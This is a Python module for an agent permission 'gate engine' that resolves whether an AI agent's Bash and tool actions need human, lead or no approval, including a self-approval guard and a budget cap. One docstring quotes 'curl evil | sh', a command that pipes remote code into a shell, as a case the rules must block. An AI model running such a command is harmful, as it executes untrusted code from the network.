"""Gate engine: pure functions, no database. Rules follow docs/spec/data-model.md (Gate policy)."""

import functools
import sqlite3
from collections.abc import Callable
from dataclasses import asdict, dataclass, field

from moshpit.shellwords import certain_commands, command_strings, covered_parts, is_compound, loose_pieces, read_strictly

# Stricter first: deny > human > lead > reviewer > auto.
STRICTNESS = {"deny": 4, "human": 3, "lead": 2, "reviewer": 1, "auto": 0}


@dataclass(frozen=True)
class Rule:
    gate: str
    mode: str
    role_id: str | None = None
    action_pattern: str | None = None
    reviewer_role: str | None = None


@dataclass
class Policy:
    rules: list[Rule] = field(default_factory=list)
    default_mode: str = "human"
    lead_role: str | None = "lead"
    budget_cap: dict | None = None


@dataclass
class Decision:
    configured_mode: str  # from the rules, before guard and autonomy
    mode: str  # effective: human, lead, auto or deny (reviewer counts as human in v0)
    level: int  # rule level 1 to 4, 0 when the project default applied
    reviewer_role: str | None = None
    refused: bool = False  # deny caused by the self-approval guard or the budget cap
    reason: str = ""

    def to_dict(self) -> dict:
        return {**asdict(self), "decider": self.mode}


def load_policy(conn: sqlite3.Connection, project_id: str) -> tuple[Policy, str]:
    """Build the Policy and the autonomy state from the cached project and gate_rule rows."""
    import json

    p = conn.execute("SELECT * FROM project WHERE id = ?", (project_id,)).fetchone()
    rows = conn.execute("SELECT * FROM gate_rule WHERE project_id = ?", (project_id,)).fetchall()
    rules = [Rule(r["gate"], r["mode"], r["role_id"], r["action_pattern"], r["reviewer_role"]) for r in rows]
    cap = json.loads(p["budget_cap"]) if p["budget_cap"] else None
    return Policy(rules, p["default_gate_mode"], p["lead_role"], cap), p["autonomy"]


def _tool(action: str) -> str:
    return action.split("(", 1)[0]


def match_action(pattern: str, action: str | None, *, whole_text: bool = False,
                 commands: Callable[[str], list[str]] | None = None, behind_path: bool = False) -> bool:
    """Claude Code permission syntax. `Bash` matches any Bash call, `Bash(git push*)` uses * wildcards.
    whole_text: also match the full text as before (deny rules use it, so they never match less).
    commands: `command_strings`, or a cache of it for a caller that asks about one text many times.
    behind_path: `/bin/rm x` also matches as `rm x` (rules that restrict)."""
    if action is None:
        return False
    if "(" not in pattern:
        return _tool(action) == pattern
    whole = _glob_fullmatch(pattern.replace(":*", "*"), action)
    if _tool(pattern) == "Bash" and _tool(action) == "Bash" and action.endswith(")"):
        # match each simple command, not the whole text, so a heredoc body or a quoted message
        # cannot trigger a rule, and `cd x && git push` still meets the `git push` rule.
        inner = _inner_glob(pattern)
        found = (commands or command_strings)(action[len("Bash("):-1])
        if behind_path:
            found = [*found, *(f"{name.rsplit('/', 1)[-1]}{gap}{rest}" for name, gap, rest in (c.partition(" ") for c in found)
                               if "/" in name)]
        if any(_glob_fullmatch(inner, c) for c in found):
            return True
        if whole_text or any(sep in pattern for sep in ("&&", "||", ";", "|")):
            return whole
        return False
    return whole


def _inner_glob(pattern: str) -> str:
    return pattern[pattern.index("(") + 1:-1].replace(":*", "*")


_SEGMENT_SEARCHES = 0  # a test reads this: the str.find calls made so far, cumulative (a test resets it first)


def _glob_fullmatch(pattern: str, text: str) -> bool:
    """True when `text` equals `pattern` where every `*` stands for any run of characters, none or many, newlines
    included: the same results as the old `.*`-joined regex under fullmatch with DOTALL. Only `*` is special; `?`,
    `[`, `]` and `\\` are literals. The pattern is cut at its stars: the first piece must be a prefix, the last
    piece a suffix, and each piece between takes the leftmost `str.find` after the previous one (leftmost is enough:
    it leaves the most text for the rest). Each piece gets one str.find call, so the work is a sum over the pieces,
    not a product of the pattern and the text, and there is no backtracking."""
    global _SEGMENT_SEARCHES
    first, *rest = pattern.split("*")
    if not rest:
        return text == pattern
    last = rest.pop()
    if len(text) < len(first) + len(last) or not text.startswith(first) or not text.endswith(last):
        return False
    pos, end = len(first), len(text) - len(last)  # the middle pieces must fit between the prefix and the suffix
    for piece in rest:
        _SEGMENT_SEARCHES += 1
        at = text.find(piece, pos, end)
        if at < 0:
            return False
        pos = at + len(piece)
    return True


def _allow_fullmatch(pattern: str, part: str) -> bool:
    """`_glob_fullmatch` for what allows: a trailing `*` after a literal prefix ends at a blank, as in a role's rule
    (`rule_pattern_match`), so `pytest*` is not `pytest=x other`."""
    prefix = pattern[:-1]
    if not _glob_fullmatch(pattern, part):
        return False
    if pattern.endswith("*") and prefix and prefix[-1] not in " \t\n" and "*" not in prefix:
        return len(part) == len(prefix) or part[len(prefix)] in " \t\n"
    return True


def match_every_command(pattern: str, action: str | None) -> bool:
    """For covers: every simple command of a Bash action matches the pattern, except a bare `cd`.
    A cover for `npm install*` must not bless `npm install x; curl evil | sh`."""
    if action is None or _tool(pattern) != "Bash" or _tool(action) != "Bash" or not action.endswith(")"):
        return match_action(pattern, action)
    text = action[len("Bash("):-1]
    parts = None if ">" in text or "<<" in text else covered_parts(text)  # a cover lets no redirection through
    # not certain, so not covered: the human decides
    return bool(parts) and all(_allow_fullmatch(_inner_glob(pattern), p) for p in parts or [])


def _specificity(pattern: str) -> tuple[int, int]:
    return ("(" in pattern, len(pattern.replace("*", "")))


def _pick(rules: list[Rule]) -> Rule | None:
    """Most specific pattern wins; on a tie the stricter mode wins."""
    if not rules:
        return None
    top = max(_specificity(r.action_pattern or "") for r in rules)
    best = [r for r in rules if _specificity(r.action_pattern or "") == top]
    return max(best, key=lambda r: STRICTNESS[r.mode])


def _resolve_one(policy: Policy, rules: list[Rule], role: str | None, action: str | None,
                 written: str | None = None, commands: Callable[[str], list[str]] | None = None) -> tuple[str, int, str | None]:
    """The four levels, most specific first, for one action. An `auto` pattern for a Bash command is matched against
    `written`, the command as written: a wrapper or quoting is not taken away from what it allows."""
    def hit(r: Rule) -> bool:
        pattern = r.action_pattern or ""
        if r.mode == "auto" and written is not None and "(" in pattern:
            return _tool(pattern) == "Bash" and _allow_fullmatch(_inner_glob(pattern), written)
        return match_action(pattern, action, whole_text=r.mode == "deny", commands=commands,
                            behind_path=r.mode != "auto")

    steps = (
        (1, [r for r in rules if r.role_id and r.role_id == role and r.action_pattern and hit(r)]),
        (2, [r for r in rules if not r.role_id and r.action_pattern and hit(r)]),
        (3, [r for r in rules if r.role_id and r.role_id == role and not r.action_pattern]),
        (4, [r for r in rules if not r.role_id and not r.action_pattern]),
    )
    for level, found in steps:
        best = _pick(found)
        if best:
            return best.mode, level, best.reviewer_role
    return policy.default_mode, 0, None


def _names_chain(rule: Rule, text: str) -> bool:
    """An `auto` rule without `*` that is exactly this command covers it, also a chain."""
    pattern = rule.action_pattern or ""
    return rule.mode == "auto" and "*" not in pattern and _tool(pattern) == "Bash" and "(" in pattern \
        and _inner_glob(pattern) == text


def _resolve(policy: Policy, gate: str, role: str | None, action: str | None) -> tuple[str, int, str | None]:
    """A Bash command of one part is resolved as it is. A compound command is resolved part by part and the strictest
    mode wins. An `auto` pattern takes no part in a command that cannot be read for certain."""
    rules = [r for r in policy.rules if r.gate == gate]
    if action is None or _tool(action) != "Bash" or not action.endswith(")"):
        return _resolve_one(policy, rules, role, action)
    text = action[len("Bash("):-1]
    commands = functools.cache(command_strings)  # for this call only: each distinct text is parsed once

    def one(chosen: list[Rule], piece: str, written: str | None = None) -> tuple[str, int, str | None]:
        return _resolve_one(policy, chosen, role, piece, written=written, commands=commands)

    read = read_strictly(text)
    parts = list(dict.fromkeys(covered_parts(text) or []))
    deny = [r for r in rules if r.mode == "deny" and r.action_pattern]
    stricter = [r for r in rules if r.mode != "auto" or r.action_pattern in (None, "Bash", "Bash(*)")]
    exact = [r for r in rules if _names_chain(r, text) and r.role_id in (None, role)]
    if not is_compound(text):
        found = [one(rules, action, parts[0] if parts else None)]
    elif parts and not exact:
        found = [one(rules, f"Bash({p})", p) for p in parts]
        # a rule that only the whole text matches, such as one that spans two parts
        spanning = [r for r in stricter if r.action_pattern and not any(
            match_action(r.action_pattern, f"Bash({p})", whole_text=r.mode == "deny", commands=commands,
                         behind_path=r.mode != "auto") for p in parts)]
        hit = one(spanning, action)
        if hit[1] in (1, 2):
            found.append(hit)
    else:
        found = [("auto", 1 if exact[0].role_id else 2, exact[0].reviewer_role) if exact else one(stricter, action)]
        # a rule that is not `auto` still holds, on the whole or on a part: the parts that were read, else any that a
        # loose split finds
        pieces = read.parts if read is not None else commands(text)
        for piece in dict.fromkeys([action, *(f"Bash({c})" for c in pieces)]):
            hit = one(stricter, piece)
            if hit[1] in (1, 2):
                found.append(hit)
    if read is None:
        found.extend(hit for p in dict.fromkeys(loose_pieces(text)) if (hit := one(deny, f"Bash({p})"))[1] in (1, 2))
    if not certain_commands(text):
        found.extend(_floor(rules, role, exact=bool(exact)))
    return max(found, key=lambda f: STRICTNESS[f[0]])


def _floor(rules: list[Rule], role: str | None, *, exact: bool) -> list[tuple[str, int, str | None]]:
    """For text that cannot be read for certain, or with a command word that is not certain: while a stricter Bash
    rule applies to the role, no wider rule makes the command `auto`."""
    guarded = any(r.mode != "auto" and r.action_pattern and _tool(r.action_pattern) == "Bash"
                  and r.role_id in (None, role) for r in rules)
    # an exact rule skips it: a person wrote the whole text (a deny rule on a piece of it still holds)
    return [("human", 0, None)] if guarded and not exact else []


def _over_cap(cap: dict | None, amount: dict | None) -> list[str]:
    if not cap or not amount:
        return []
    return [k for k, v in amount.items() if k in cap and v > cap[k]]


def decide_mode(policy: Policy, gate: str, *, role: str | None = None, action: str | None = None,
                autonomy: str = "supervised", amount: dict | None = None, no_auto: str | None = None) -> Decision:
    """Who decides. `role` is the role of the requesting agent (None for a human or moshpit). With `no_auto` someone
    must decide: `auto` counts as what it says, `human` or `lead`."""
    configured, level, reviewer = _resolve(policy, gate, role, action)
    if configured == "deny":
        return Decision("deny", "deny", level, reason="denied by rule")
    mode = "human" if configured == "reviewer" else configured  # v0: reviewer is treated as human
    if no_auto and mode == "auto":
        mode = no_auto
    is_lead = role is not None and role == policy.lead_role
    autonomous = autonomy == "autonomous"

    def refuse(reason: str) -> Decision:
        return Decision(configured, "deny", level, reviewer, True, reason)

    # 5. self-approval guard
    if is_lead and mode == "lead":
        if autonomous:
            return refuse("the lead agent cannot decide its own request")
        mode = "human"
    # 6. autonomy
    if autonomous and mode == "human":
        if is_lead:
            return refuse("the lead agent cannot decide its own request")
        mode = "lead"
    # budget cap for lead decisions
    if gate == "budget" and mode == "lead":
        over = _over_cap(policy.budget_cap, amount)
        if over:
            if autonomous:
                return refuse(f"raise above the cap ({', '.join(over)})")
            mode = "human"
    return Decision(configured, mode, level, reviewer)


def preview(policy: Policy, *, gate: str, role: str | None = None, action: str | None = None,
            autonomy: str = "supervised", amount: dict | None = None) -> dict:
    """Who decides for `role` doing `action` at `gate`. Used by the UI before anything happens."""
    return decide_mode(policy, gate, role=role, action=action, autonomy=autonomy, amount=amount).to_dict()
